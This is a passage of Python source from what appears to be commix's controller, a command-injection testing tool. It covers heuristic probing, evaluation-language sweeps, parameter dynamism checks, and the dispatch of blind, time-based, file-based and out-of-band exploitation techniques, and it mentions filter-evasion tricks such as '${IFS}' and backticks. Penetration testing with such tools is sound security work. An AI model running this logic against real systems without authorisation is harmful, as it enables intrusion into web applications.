              # page that explains itself ('..., a syntax error - ...') says it on every response
              # whatever the probe was. What the probe caused is what is not there to begin with.
              carried = len([warning for warning in settings.EVAL_WARNINGS if warning in html_data and warning not in baseline])
              if carried > warning_score:
                warning_score = carried
                settings.IDENTIFIED_WARNINGS = True
                answered_language = language
                detail = "identified evaluated language: '" + settings.EVAL_GRAMMAR.LABEL + "'"
        if settings.IDENTIFIED_EVAL_PROBE:
          break

      # Said once, whichever of the two the sweep came back with.
      if settings.IDENTIFIED_WARNINGS or settings.IDENTIFIED_EVAL_PROBE:
        # Pointed back at the language that answered, so the switch offered below and whatever runs
        # next both speak the one the heuristic found.
        if answered_language:
          settings.set_eval_grammar(answered_language)
        announce_heuristic_finding(detail)
        # Code injection is tested only where it was asked for, so what the heuristic saw is
        # named, the switch that would act on it is named too, and the run carries on testing
        # for command injection either way.
        if menu.options.eval_sink:
          settings.SKIP_COMMAND_INJECTIONS = True
        elif not settings.EVAL_SUGGESTED:
          settings.EVAL_SUGGESTED = True
          # The sweep already found which language answered, so the switch is offered naming it
          # rather than sending the run back over every language to find it again.
          language = settings.EVAL_GRAMMAR.NAME
          message = "Do you want to test it for code injection (i.e. option '--eval=" + language + "')? [Y/n] "
          settings.EVAL_ACCEPTED = common.read_input(message, default="Y", check_batch=True) in settings.CHOICE_YES
          if settings.EVAL_ACCEPTED:
            menu.options.eval_sink = language
            settings.SKIP_COMMAND_INJECTIONS = True
        # Asked already, and accepted: this parameter, whose own heuristic found the sink too, is tested the same way.
        elif settings.EVAL_ACCEPTED:
          menu.options.eval_sink = settings.EVAL_GRAMMAR.NAME
          settings.SKIP_COMMAND_INJECTIONS = True

    settings.EVAL_BASED_STATE = False
    # A command-only tamper dropped above for this probe's own eval syntax belongs back in play now
    # - '--eval' was declined, or never came up, and whatever runs next is a command once again.
    if menu.options.tamper:
      checks.tamper_scripts(stored_tamper_scripts=True)
    return url

  except (_urllib.error.URLError, _urllib.error.HTTPError) as err_msg:
    settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
    raise SystemExit(settings.EXIT_FAILURE)

"""
Run one technique via the given exploit() callable, updating its own state flag in settings - the shared skeleton behind the 4 functions below.
"""
"""
Run one attempt of an evaluation-sink technique per language.

Nothing the target says identifies the language evaluating the string, so where '--eval' named none,
each supported one is tried in turn until one answers. Where it named one, that is the only one
tried. The grammar is left pointing at whichever language answered, so the exploitation that follows
speaks the same one the detection did.
"""
def _run_over_languages(exploit):
  if menu.options.eval_sink != settings.EVAL_ALL_LANGUAGES:
    return exploit() is not False
  """
  A language the heuristic already recognised is the only one tried.

  Its probe came back with that language's own version, which is as much as a sweep here could
  establish - and every language tried and rejected costs a full delay on the time-based technique.
  """
  if settings.IDENTIFIED_EVAL_PROBE:
    return exploit() is not False
  languages = settings.SUPPORTED_EVAL_LANGUAGES
  # Whichever the target named for itself goes first - the others still follow, since a header
  # says what runs the page, not what evaluates a string inside it.
  if settings.IDENTIFIED_EVAL_LANGUAGE in languages:
    languages = (settings.IDENTIFIED_EVAL_LANGUAGE,) + tuple(
      _ for _ in languages if _ != settings.IDENTIFIED_EVAL_LANGUAGE)
  for language in languages:
    settings.set_eval_grammar(language)
    if len(languages) > 1 and settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Testing the '" + settings.EVAL_GRAMMAR.LABEL + "' language."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    if exploit() is not False:
      return True
  return False

# Run one technique, and say it was skipped where it did not run.
def run_technique(injection_type, technique, state_name, skip_flag_name, tech_letter, exploit, eval_sink=False):
  setattr(settings, state_name, None)
  if not getattr(settings, skip_flag_name):
    if checks.technique_selected(tech_letter, eval_sink):
      setattr(settings, state_name, _run_over_languages(exploit) if eval_sink else exploit() is not False)
  state = getattr(settings, state_name)
  if state == None or getattr(settings, skip_flag_name):
    checks.skipping_technique(technique, injection_type, state)

"""
Check if it's exploitable via classic command injection technique.
"""
def results_based_command_injection_technique(url, timesec, filename, http_request_method):
  injection_type = settings.INJECTION_TYPE.RESULTS_BASED_CI
  technique = settings.INJECTION_TECHNIQUE.RESULTS_BASED
  # Prove the injection by what the response carries back.
  def exploit():
    result = rb_handler.exploitation(url, timesec, filename, http_request_method, injection_type, technique)
    if result is not False:
      settings.IDENTIFIED_COMMAND_INJECTION = True
      settings.SKIP_CODE_INJECTIONS = True
    return result
  run_technique(injection_type, technique, "RESULTS_BASED_STATE", "SKIP_COMMAND_INJECTIONS", "r", exploit)

"""
Check if it's exploitable via dynamic code evaluation technique.
"""
def dynamic_code_evaluation_technique(url, timesec, filename, http_request_method):
  injection_type = settings.INJECTION_TYPE.RESULTS_BASED_CE
  technique = settings.INJECTION_TECHNIQUE.DYNAMIC_CODE
  # Prove the code injection by what the response carries back.
  def exploit():
    result = eb_handler.exploitation(url, timesec, filename, http_request_method, injection_type, technique)
    if result is not False:
      settings.SKIP_COMMAND_INJECTIONS = True
    return result
  run_technique(injection_type, technique, "EVAL_BASED_STATE", "SKIP_CODE_INJECTIONS", "r", exploit, eval_sink=True)

"""
Check if it's exploitable via boolean-based blind command injection technique.
"""
def boolean_based_technique(url, timesec, filename, http_request_method):
  # The branch proves execution either way - what the sink changes is only whether the command the
  # target branches on is written in the shell's language or in the one it evaluates.
  eval_sink = bool(menu.options.eval_sink)
  injection_type = settings.INJECTION_TYPE.BLIND_CE if eval_sink else settings.INJECTION_TYPE.BLIND
  technique = settings.INJECTION_TECHNIQUE.BOOLEAN_BASED
  # Prove the injection by what the page says, where the target branches on the command it ran.
  def exploit():
    result = bb_handler.exploitation(url, timesec, filename, http_request_method, injection_type, technique)
    if result is not False and not eval_sink:
      settings.IDENTIFIED_COMMAND_INJECTION = True
    return result
  run_technique(injection_type, technique, "BOOLEAN_BASED_STATE",
                "SKIP_CODE_INJECTIONS" if eval_sink else "SKIP_COMMAND_INJECTIONS", "b", exploit, eval_sink=eval_sink)

"""
Check if it's exploitable via time-based command injection technique.
"""
def timebased_technique(url, timesec, filename, http_request_method, url_time_response):
  # The delay proves execution either way - what the sink changes is only whether the payload is
  # written in the shell's language or in the one the target evaluates.
  eval_sink = bool(menu.options.eval_sink)
  injection_type = settings.INJECTION_TYPE.BLIND_CE if eval_sink else settings.INJECTION_TYPE.BLIND
  technique = settings.INJECTION_TECHNIQUE.TIME_BASED
  # Prove the injection by how long the target takes to answer.
  def exploit():
    result = tb_handler.exploitation(url, timesec, filename, http_request_method, url_time_response, injection_type, technique)
    if result is not False and not eval_sink:
      settings.IDENTIFIED_COMMAND_INJECTION = True
    return result
  # Carrying the evaluation sink, this technique is skipped by whatever skips code injection - not
  # by the flag that skips command injection, which the code injection heuristic sets on its way past.
  skip_flag = "SKIP_CODE_INJECTIONS" if eval_sink else "SKIP_COMMAND_INJECTIONS"
  run_technique(injection_type, technique, "TIME_BASED_STATE", skip_flag, "t", exploit, eval_sink=eval_sink)

"""
Check if it's exploitable via file-based command injection technique.
"""
def filebased_command_injection_technique(url, timesec, filename, http_request_method, url_time_response):
  # The file proves execution either way - what the sink changes is only whether the command that
  # fills it is reached through a shell or through the string the target evaluates.
  eval_sink = bool(menu.options.eval_sink)
  injection_type = settings.INJECTION_TYPE.BLIND_CE if eval_sink else settings.INJECTION_TYPE.BLIND
  technique = settings.INJECTION_TECHNIQUE.FILE_BASED
  # Prove the injection by a file the target writes and then serves back.
  def exploit():
    if settings.LOAD_SESSION and settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED in settings.STORED_TECHNIQUES \
       and settings.INJECTION_TECHNIQUE.FILE_BASED not in settings.STORED_TECHNIQUES:
      # Skip the writable-directory prompt when resuming, but still need a real tmp_path.
      result = tfb_handler.exploitation(url, timesec, filename, checks.default_tmp_path(), http_request_method, url_time_response)
    else:
      result = fb_handler.exploitation(url, timesec, filename, http_request_method, url_time_response, injection_type, technique)
    if result is not False and not eval_sink:
      settings.IDENTIFIED_COMMAND_INJECTION = True
    return result
  # Carrying the evaluation sink, this technique is skipped by whatever skips code injection - not
  # by the flag that skips command injection, which the code injection heuristic sets on its way past.
  skip_flag = "SKIP_CODE_INJECTIONS" if eval_sink else "SKIP_COMMAND_INJECTIONS"
  run_technique(injection_type, technique, "FILE_BASED_STATE", skip_flag, "f", exploit, eval_sink=eval_sink)

"""
Check if it's exploitable via out-of-band technique.
"""
def oob_command_injection_technique(url, timesec, filename, http_request_method):
  # The interaction proves execution either way - what the sink changes is only whether the command
  # that reaches out is written in the shell's language or in the one the target evaluates.
  eval_sink = bool(menu.options.eval_sink)
  injection_type = settings.INJECTION_TYPE.BLIND_CE if eval_sink else settings.INJECTION_TYPE.BLIND
  technique = settings.INJECTION_TECHNIQUE.OOB
  # Prove the injection by the target reaching out to somewhere else.
  def exploit():
    result = oob_handler.exploitation(url, timesec, filename, http_request_method, injection_type, technique)
    if result is not False and not eval_sink:
      settings.IDENTIFIED_COMMAND_INJECTION = True
    return result
  # Carrying the evaluation sink, this technique is skipped by whatever skips code injection - not
  # by the flag that skips command injection, which the code injection heuristic sets on its way past.
  skip_flag = "SKIP_CODE_INJECTIONS" if eval_sink else "SKIP_COMMAND_INJECTIONS"
  run_technique(injection_type, technique, "OOB_STATE", skip_flag,
                settings.OOB_TECHNIQUE_LETTER, exploit, eval_sink=eval_sink)

"""
Check parameter in HTTP header.
"""
def check_parameter_in_http_header(check_parameter, place):
  inject_http_headers = False
  # Answered from the place the parameter was dispatched from, never from what it is called: a
  # field named after a header is still a field, and a header is one wherever its value came from.
  if place in settings.HTTP_HEADER_PLACES:
    if settings.ACCEPT_VALUE not in settings.CUSTOM_HEADER_VALUE:
      inject_http_headers = True
  else:
    init_http_header_injection_status()
  return inject_http_headers

"""
Whether what a parameter does to the page is worth the request it takes to find out.

Where the answer decides something, and where it explains something. '--skip-static' is the first:
it acts on the answer by leaving the parameter alone. The boolean-based technique is the second,
and was once left out of this on the grounds that no technique here reads a page by comparing it -
which is the one thing that technique does, telling its true from its false by how far two pages
differ. A parameter that changes no page at all has no such difference to give, so the whole
boundary matrix is spent on it and what gets reported is a target that is not injectable, for a
reason the run had already measured and said nothing about.
"""
def dynamism_worth_asking():
  return bool(menu.options.skip_static or
              checks.technique_selected("b", eval_sink=bool(menu.options.eval_sink)))

"""
Whether changing the parameter changes the response at all.

The baseline both readings are taken against is the target's own and was taken when it was first
reached, so this costs the one request that puts something else in the parameter's place. Only
'--skip-static' skips on the answer; everything else is told and carries on.
"""
def check_parameter_dynamism(url, http_request_method, check_parameter):
  if settings.LOAD_SESSION or not settings.TESTABLE_VALUE or not dynamism_worth_asking():
    return

  marker = settings.TESTABLE_VALUE + settings.INJECT_TAG

  # Build the request, with the value carried wherever the parameter lives.
  def build(header_name, option_value, value):
    if settings.USER_DEFINED_POST_DATA:
      data = settings.USER_DEFINED_POST_DATA.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER)
    else:
      data = None
    request = _urllib.request.Request(url, data, method=http_request_method)
    headers.do_check(request)
    request.add_header(header_name, option_value.replace(marker, value))
    return request

  if settings.COOKIE_INJECTION and menu.options.cookie and marker in menu.options.cookie:
    param_label = "Cookie parameter '" + check_parameter + "'"
    fetch = lambda v: build(settings.COOKIE, menu.options.cookie, v)
  elif settings.USER_AGENT_INJECTION and menu.options.agent and marker in menu.options.agent:
    param_label = "User-Agent HTTP header"
    fetch = lambda v: build(settings.USER_AGENT, menu.options.agent, v)
  elif settings.REFERER_INJECTION and menu.options.referer and marker in menu.options.referer:
    param_label = "Referer HTTP header"
    fetch = lambda v: build(settings.REFERER, menu.options.referer, v)
  elif settings.HOST_INJECTION and menu.options.host and marker in menu.options.host:
    param_label = "Host HTTP header"
    fetch = lambda v: build(settings.HOST, menu.options.host, v)
  else:
    in_data = bool(menu.options.data) and marker in menu.options.data
    if not in_data and marker not in url:
      return
    param_label = ("POST" if in_data else "GET") + " parameter '" + check_parameter + "'"
    # Fetch the URL with one value in place of the parameter's own.
    def fetch(v):
      if in_data:
        data = menu.options.data.replace(marker, v)
        request = _urllib.request.Request(url, data.encode(settings.DEFAULT_CODEC, errors=settings.RAW_BYTE_HANDLER), method=http_request_method)
      else:
        request = _urllib.request.Request(url.replace(marker, v), method=http_request_method)
      headers.do_check(request)
      return request

  info_msg = "Testing if " + param_label + " is dynamic."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))

  placeholder = ''.join(random.choice(string.ascii_uppercase) for _ in range(3))

  # Sent the way every other request is, so the pacing, retries and error handling that hold for
  # the scan hold here too.
  def _body(value):
    response = requests.get_request_response(fetch(value))
    if not response or isinstance(response, bool):
      return None
    try:
      return checks.comparable_page(checks.process_page_content(response, action="decode"))
    except Exception:
      return None

  """
  The page as the target answers it with the value it was given, and how much it moves between two
  such answers, are the target's own - not this parameter's. Both were taken once, when the target
  was first reached, so what is left to ask here is what the page looks like with something else in
  the parameter's place: one request, against a baseline every parameter shares.
  """
  real_body = settings.ORIGINAL_PAGE_COMPARABLE or None
  noise = settings.PAGE_NOISE_RATIO
  if real_body is None:
    real_body = _body(settings.TESTABLE_VALUE)
    # The same value asked for twice: whatever differs between these two is the page moving on its
    # own, and a parameter is only dynamic where it changes the response by more than that.
    repeat_body = _body(settings.TESTABLE_VALUE)
    if real_body is None or repeat_body is None:
      return
    noise = checks.page_ratio(real_body, repeat_body)

  placeholder_body = _body(placeholder)
  if placeholder_body is None:
    return

  changed = checks.page_ratio(real_body, placeholder_body)
  if changed >= max(noise, settings.STABILITY_SIMILARITY_THRESHOLD):
    warn_msg = param_label + " does not appear to be dynamic."
    settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))
    return False
  # Said plainly, not held back for '-v': the run asked for this check, so its answer is news
  # either way.
  info_msg = param_label + " appears to be dynamic."
  settings.print_data_to_stdout(settings.print_info_msg(info_msg))
  return True

"""
Replace the parameter value with a placeholder an earlier run already confirmed the payload through.

Not decided here on how the target answers the placeholder on its own. The value is what the command
before the payload is given, so one the target was not answering on changes what that command does -
a hostname that does not resolve where the real one did, failing where it used to succeed. A
separator that chains on that command having succeeded then never fires, and one that chains on its
having failed fires where the real value would never have let it, so the finding is either missed
outright or is one that does not reproduce. Nothing available before the payload has an oracle tells
those apart: a value worth skipping at all is one the target spends time on, and that time is the
command's own. So the exchange is made after detection instead, where the boundary it was found on
can re-ask the question and the answer says whether the placeholder still carries it.
"""
def attempt_skip_testable_value(url, http_request_method, check_parameter):
  if not settings.TESTABLE_VALUE or not settings.LOAD_SESSION:
    return url
  if any((settings.COOKIE_INJECTION, settings.USER_AGENT_INJECTION, settings.REFERER_INJECTION,
          settings.HOST_INJECTION, settings.CUSTOM_HEADER_INJECTION)):
    return url

  marker = settings.TESTABLE_VALUE + settings.INJECT_TAG
  in_data = bool(menu.options.data) and marker in menu.options.data
  in_url = marker in url
  if not in_data and not in_url:
    return url

  # Confirmed on the run that stored it, through the boundary it was found on, so it is taken as it
  # stands rather than asked about again.
  stored_placeholder = session_handler.check_stored_testable_value(url, check_parameter, http_request_method)
  if not stored_placeholder:
    return url
  if in_data:
    menu.options.data = menu.options.data.replace(marker, stored_placeholder + settings.INJECT_TAG)
  else:
    url = url.replace(marker, stored_placeholder + settings.INJECT_TAG)
  settings.TESTABLE_VALUE_STOOD_IN_FOR = settings.TESTABLE_VALUE
  settings.TESTABLE_VALUE = stored_placeholder
  settings.TESTABLE_VALUE_OPTIMIZED = True
  return url

"""
Proceed to the injection process for the appropriate parameter.
"""
def injection_process(url, check_parameter, http_request_method, filename, timesec, place):
  # Every parameter starts with its value kept, whatever the one before it needed: the pass that
  # replaces it is reached per parameter, and exploitation follows within this same call, so leaving
  # the mode set would only decide how the parameters after this one are tested.
  settings.REPLACE_VALUE = False
  # Every parameter is asked the value question for itself: one that needed its value says nothing
  # about the next, and a refusal carried over would have the next parameter pay the slow price too.
  settings.VALUE_SKIPPED_EARLY = None
  settings.VALUE_SKIP_REFUSED = False
  # Named with '--param-filter': a parameter is tested only where it travels in one of the places
  # asked for, and nothing is said about the rest - naming them is saying which ones matter.
  if settings.PARAM_FILTER_PLACES and str(place).upper() not in settings.PARAM_FILTER_PLACES:
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "Skipping the '" + str(place) + "' parameter '" + str(check_parameter) + "', which '--param-filter' does not name."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    return
  # Matched with '--param-exclude', against the parameter's own name and against the place it
  # travels in, either of which is enough to leave it alone.
  if menu.options.param_exclude and (re.search(menu.options.param_exclude, str(check_parameter), re.I) or \
     re.search(menu.options.param_exclude, str(place), re.I)):
    info_msg = "Skipping the parameter '" + str(check_parameter) + "', excluded with '--param-exclude'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return

  settings.NOT_TESTABLE_PARAMETERS = False
  reset_parameter_state()
  # A parameter with a finding of its own stored is tested with the techniques it was found through,
  # where no '--technique' was given - one with nothing stored is tested with all of them.
  if not settings.USER_APPLIED_TECHNIQUE and settings.STORED_TECHNIQUES and not menu.options.ignore_session:
    stored = session_handler.applied_techniques(url, http_request_method, check_parameter, place)
    if stored:
      menu.options.tech = stored
  # Bound here rather than where the techniques run: the parameter may be skipped before reaching
  # them, and the loop over operating systems below reads this either way.
  end_detection = False

  # False only where the check ran and the response never moved with the parameter - where it did
  # not run, nothing was learned and the parameter is tested as it would have been.
  """
  Recognised before the value can be swapped for a placeholder below: a value that has been thrown
  away is one nothing can notice the encoding of.

  Where it is written in something, the request is rewritten to carry what it stands for, and the
  writing back is done on the way out - so everything in between is testing the value the target
  itself will read, rather than the envelope it arrived in.
  """
  # What the value stands for, once whatever it is written in has been taken off it.
  def read_value_as(description):
    nonlocal url
    """
    Read off the value the target reads, not the spelling the URL carries it in.

    A query string writes a base64 value's own padding as '%3D', so taken as it arrived the value
    is not base64 at all and a parameter that carries one perfectly well is refused for not
    carrying one. Writing it back out is already done on the unquoted value, so reading it in is
    done the same way here.
    """
    carried = _urllib.parse.unquote(settings.TESTABLE_VALUE)
    decoded = checks.strip_encoding(carried, description)
    # Written out again it has to give back what arrived, or what was read was not the value.
    if checks.apply_encoding(decoded, description) != carried:
      raise ValueError("the value is not written in that encoding")
    settings.VALUE_ENCODING = description
    if decoded != settings.TESTABLE_VALUE:
      if menu.options.data:
        menu.options.data = menu.options.data.replace(settings.TESTABLE_VALUE, decoded)
      # The envelope is taken off wherever the value rides, not just in the body and the URL - a
      # carrier left holding the written-out value appends the payload to that instead, and what
      # goes out is the whole envelope with the payload after it rather than the value replaced.
      for option in ("cookie", "header", "headers", "host", "referer", "agent", "auth_cred"):
        carried = getattr(menu.options, option, None)
        if carried and settings.TESTABLE_VALUE in str(carried):
          setattr(menu.options, option, str(carried).replace(settings.TESTABLE_VALUE, decoded))
      if settings.CUSTOM_HEADER_INJECTION:
        settings.CUSTOM_HEADER_VALUE = settings.CUSTOM_HEADER_VALUE.replace(settings.TESTABLE_VALUE, decoded)
      url = url.replace(settings.TESTABLE_VALUE, decoded)
      settings.TESTABLE_VALUE = decoded

  # Read off the value itself, not the spelling the URL carries it in: a base64 value's own padding
  # rides as '%3D', and a descriptor worked out from that reads the value as carrying none - so
  # writing it back out drops the padding and the value no longer matches what arrived.
  named = checks.named_encoding(check_parameter, _urllib.parse.unquote(settings.TESTABLE_VALUE))
  if settings.LOAD_SESSION:
    """
    A finding read back from a session carries the encoding it was made with, so there is nothing
    to work out here. A name is only a fallback for a row stored before that was kept - and there,
    a value that will not decode is one that was stored already decoded.
    """
    if named and not settings.VALUE_ENCODING:
      try:
        read_value_as(named)
      except Exception:
        pass
  elif named:
    # Named for this parameter, which settles it without asking.
    try:
      read_value_as(named)
    except Exception:
      err_msg = "The " + str(check_parameter) + " parameter does not carry a valid "
      err_msg += str(settings.PARAMETER_ENCODINGS.get(check_parameter, settings.PARAMETER_ENCODING_DEFAULT))
      err_msg += "-encoded value ('" + str(settings.TESTABLE_VALUE) + "')."
      settings.print_data_to_stdout(settings.print_critical_msg(err_msg))
      raise SystemExit(settings.EXIT_FAILURE)
  elif not menu.options.skip_heuristics:
    # Otherwise it is recognised, and what it stands for is what the rest of the run tests.
    decoded, _encoding = checks.recognise_payload(payload=settings.TESTABLE_VALUE)
    if settings.VALUE_ENCODING and decoded != settings.TESTABLE_VALUE:
      if menu.options.data:
        menu.options.data = menu.options.data.replace(settings.TESTABLE_VALUE, decoded)
      url = url.replace(settings.TESTABLE_VALUE, decoded)
      settings.TESTABLE_VALUE = decoded

  is_dynamic = check_parameter_dynamism(url, http_request_method, check_parameter)
  if is_dynamic is False and menu.options.skip_static and not checks.explicitly_testable(check_parameter):
    info_msg = "Skipping static parameter '" + check_parameter + "'."
    settings.print_data_to_stdout(settings.print_info_msg(info_msg))
    return

  url = attempt_skip_testable_value(url, http_request_method, check_parameter)

  # Both, where the target's own answer did not identify one - that being what the question asked.
  # Taken by name: the class carries more attributes than the two, so slicing them handed back a
  # module path as an operating system.
  if settings.CHECK_BOTH_OS:
    os_targets = [settings.OS.UNIX, settings.OS.WINDOWS][:settings.OS_CHECKS_NUM]
    # The one the banner suggested first, where it suggested one.
    if settings.OS_HINTED and settings.TARGET_OS in os_targets:
      os_targets.sort(key=lambda name: name != settings.TARGET_OS)
  else:
    os_targets = [settings.TARGET_OS or settings.OS.UNIX]

  # The shells already swept, by the one each pass actually ended up testing as - a heuristic can settle on the other one mid-pass.
  swept = set()
  # What the code injection probes were last written through without an answer: they are the same for either shell.
  unanswered_probes = None
  # Loop over the selected OS targets
  for os_target in os_targets:
    if os_target in swept:
      continue
    # A heuristic on an earlier pass may have settled which shell answers. Sweeping the other one
    # then costs a second full pass and, worse, writes over what was identified.
    if settings.IDENTIFIED_TARGET_OS and settings.TARGET_OS != os_target:
      continue
    settings.TARGET_OS = os_target
    # What was confirmed before this pass, so that a finding made in it is known for this pass's own.
    confirmed_before = len(settings.CONFIRMED_INJECTION_POINTS)

    if settings.PERFORM_BASIC_SCANS:
      if not settings.LOAD_SESSION:
        settings.LOAD_SESSION = None
      basic_level_checks()

    inject_http_headers = check_parameter_in_http_header(check_parameter, place)

    if inject_http_headers:
      checks.define_vulnerable_http_header(check_parameter)

    # User-Agent/Referer/Host/Custom HTTP header Injection(s)
    if any((settings.USER_AGENT_INJECTION, settings.REFERER_INJECTION, settings.HOST_INJECTION, settings.CUSTOM_HEADER_INJECTION)):
      header_name = ""
      the_type = "HTTP Header"
      inject_parameter = " parameter '" + check_parameter + "'"
    else:
      if settings.COOKIE_INJECTION:
        header_name = settings.COOKIE
      else:
        header_name = ""
      the_type = " parameter"
      inject_parameter = " '" + check_parameter + "'"

    # Nothing left to probe when all required time-related techniques were resumed.
    time_techniques_resumed = False
    if checks.technique_selected("t") or checks.technique_selected("f"):
      needed_time_techniques = set()
      if checks.technique_selected("t"):
        needed_time_techniques.add(settings.INJECTION_TECHNIQUE.TIME_BASED)
      if checks.technique_selected("f"):
        needed_time_techniques.add(settings.INJECTION_TECHNIQUE.TEMP_FILE_BASED)
      time_techniques_resumed = settings.LOAD_SESSION and needed_time_techniques.issubset(settings.STORED_TECHNIQUES.keys())

    # Defer response-time estimation until a time-related technique is about to run.
    url_time_response = 0
    _time_warmup_done = False
    # Take the timing model once, before the first technique that needs one.
    def _ensure_time_warmup():
      nonlocal timesec, url_time_response, _time_warmup_done
      # The time-related techniques of a code sink are held back by the flag of their own, not the command one.
      if _time_warmup_done or (settings.SKIP_CODE_INJECTIONS if menu.options.eval_sink else settings.SKIP_COMMAND_INJECTIONS):
        return
      _time_warmup_done = True
      if time_techniques_resumed:
        url_time_response = 0
      elif settings.ESTIMATED_TIMESEC is not None:
        # How long the target takes to answer is the target's own, not this parameter's: measured
        # once, and read by every parameter after it.
        timesec, url_time_response = settings.ESTIMATED_TIMESEC, settings.URL_TIME_RESPONSE
      else:
        timesec, url_time_response = requests.estimate_response_time(url, timesec, http_request_method)
        settings.ESTIMATED_TIMESEC = timesec

    # Load modules
    modules_handler.load_modules(url, http_request_method, filename)

    settings.CHECKING_PARAMETER = ""
    if not header_name == settings.COOKIE and not the_type == "HTTP Header":
      settings.CHECKING_PARAMETER = checks.check_http_method(url)
      settings.CHECKING_PARAMETER += body_kind_label(place)
    if header_name == settings.COOKIE :
       settings.CHECKING_PARAMETER += str(header_name) + str(the_type) + str(inject_parameter)
    elif the_type == "HTTP Header":
       settings.CHECKING_PARAMETER += check_parameter.title() + " HTTP Header"
    else:
       settings.CHECKING_PARAMETER += str(the_type) + str(header_name) + str(inject_parameter)

    if check_parameter in settings.CUSTOM_INJECTION_MARKER_PARAMETERS_LIST and not checks.already_tested(place, check_parameter):
      settings.CHECKING_PARAMETER = "(custom) " + settings.CHECKING_PARAMETER

    """
    A rewrite adopted for the parameter before this one is dropped here.

    What got past that parameter's filter says nothing about this one, and the scripts are not free
    to carry: '${IFS}' in place of every space is itself filtered on some targets, so a parameter
    that would have answered a plain payload is reported as not injectable instead - found only by
    testing it on its own. Whatever this parameter needs, it adopts again for itself.
    """
    checks.drop_auto_tampers()

    if not settings.LOAD_SESSION:
      info_msg = "Setting " + settings.CHECKING_PARAMETER  + " for tests."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))

    # Whether the user cut the heuristic short, in which case what it found - nothing, so far - is not its answer.
    heuristic_interrupted = False
    if menu.options.skip_heuristics:
      if settings.VERBOSITY_LEVEL != 0:
        debug_msg = "Skipping heuristic (basic) test on the " + settings.CHECKING_PARAMETER + "."
        settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
      # Nothing was asked of the target, so nothing has said which shell it is - which is still a question, not an answer of "Unix".
      if not settings.LOAD_SESSION:
        settle_unknown_os(os_targets)
    else:
      if not settings.LOAD_SESSION:
        checks.recognise_payload(payload=settings.TESTABLE_VALUE)
        info_msg = "Performing heuristic (basic) test on the " + settings.CHECKING_PARAMETER + "."
        settings.print_data_to_stdout(settings.print_info_msg(info_msg))

        # One stage at a time: on Ctrl-C, 'continue' runs the interrupted stage again and 'skip' skips that stage alone.
        def _heuristic_stage(stage, url):
          while True:
            try:
              return stage(url, http_request_method, check_parameter, place), False
            except KeyboardInterrupt:
              try:
                checks.handle_detection_interrupt(filename, url)
              except settings.RetryTechniqueException:
                continue
              except settings.SkipTechniqueException:
                return url, True

        try:
          url, heuristic_interrupted = _heuristic_stage(command_injection_heuristic_basic, url)

          # Asked for out-of-band, so probe the channel either way: whether the target can reach it
          # at all, and over which client, is a separate question from whether it is injectable.
          if menu.options.oob:
            url = oob_heuristic_basic(url, http_request_method, check_parameter, place)

          # What this looks for is the sink, not a technique, so which technique will carry it has no
          # bearing on whether it is worth looking - and where the switch was not given at all, this
          # is what offers it.
          probes = (menu.options.eval_sink, menu.options.tamper, list(settings.MULTI_ENCODED_PAYLOAD))
          if not settings.IDENTIFIED_COMMAND_INJECTION and probes != unanswered_probes:
            # Check for identified warnings
            url, skipped = _heuristic_stage(code_injections_heuristic_basic, url)
            heuristic_interrupted = heuristic_interrupted or skipped
            if not skipped and not settings.IDENTIFIED_WARNINGS and not settings.IDENTIFIED_EVAL_PROBE:
              unanswered_probes = probes
        except KeyboardInterrupt:
          try:
            checks.handle_detection_interrupt(filename, url)
          except (settings.SkipTechniqueException, settings.RetryTechniqueException):
            # No technique is running yet at this stage - just skip past heuristics.
            heuristic_interrupted = True
          except settings.EndDetectionPhaseException:
            settings.END_DETECTION = True
            break
        except settings.EndDetectionPhaseException:
          settings.END_DETECTION = True
          break

        # Asked last and only where nothing else could answer, "no" still being a fair answer.
        settle_unknown_os(os_targets)

        # The probe above is written with the same '$(...)' every payload after it is, so a filter
        # on that one character refuses it before the sink is reached - and the parameter is put
        # down as not injectable rather than as asked the wrong way. One more ask, with the
        # substitution written as backticks, settles which of the two it was. Paid for only where
        # the probe already found nothing, and only once the user has said it is worth paying.
        if not settings.IDENTIFIED_COMMAND_INJECTION and not settings.IDENTIFIED_WARNINGS and not settings.IDENTIFIED_EVAL_PROBE and \
           checks.may_retry_through_backticks() and checks.backtick_retry_consent():
          settings.AUTO_TAMPER.append("backticks")
          checks.tamper_scripts(stored_tamper_scripts=False)
          url = command_injection_heuristic_basic(url, http_request_method, check_parameter, place)
          if not settings.IDENTIFIED_COMMAND_INJECTION and not settings.IDENTIFIED_WARNINGS and not settings.IDENTIFIED_EVAL_PROBE:
            # It answered nothing either, so the rest of this parameter is not carried through a
            # script that turned out to be about something else.
            checks.drop_auto_tampers()

        # An unfinished test says nothing about the parameter - least of all enough to skip it under '--smart'.
        if not settings.IDENTIFIED_COMMAND_INJECTION and not settings.IDENTIFIED_WARNINGS and not settings.IDENTIFIED_EVAL_PROBE and not heuristic_interrupted:
          settings.HEURISTIC_TEST.POSITIVE = False
          warn_msg = "Heuristic (basic) test shows that "
          warn_msg += settings.CHECKING_PARAMETER + " might not be injectable."
          settings.print_data_to_stdout(settings.print_bold_warning_msg(warn_msg))

    if (menu.options.smart and not settings.HEURISTIC_TEST.POSITIVE) or (menu.options.smart and menu.options.skip_heuristics):
      info_msg = "Skipping "
      info_msg += settings.CHECKING_PARAMETER + "."
      settings.print_data_to_stdout(settings.print_info_msg(info_msg))
      settings.HEURISTIC_TEST.POSITIVE = True
    else:
      if menu.options.failed_tries and \
         menu.options.tech and not "f" in menu.options.tech:
        warn_msg = "Due to the provided (unsuitable) injection technique"
        warn_msg += "s"[len(menu.options.tech) == 1:][::-1] + ", "
        warn_msg += "ignoring the option '--failed-tries'."
        settings.print_data_to_stdout(settings.print_warning_msg(warn_msg))

      # Procced with file-based blind command injection technique,
      # once the user provides the path of web server's root directory.
      if menu.options.web_root and settings.USER_APPLIED_TECHNIQUE and not "f" in menu.options.tech:
        menu.options.web_root = checks.normalize_target_dir(menu.options.web_root)
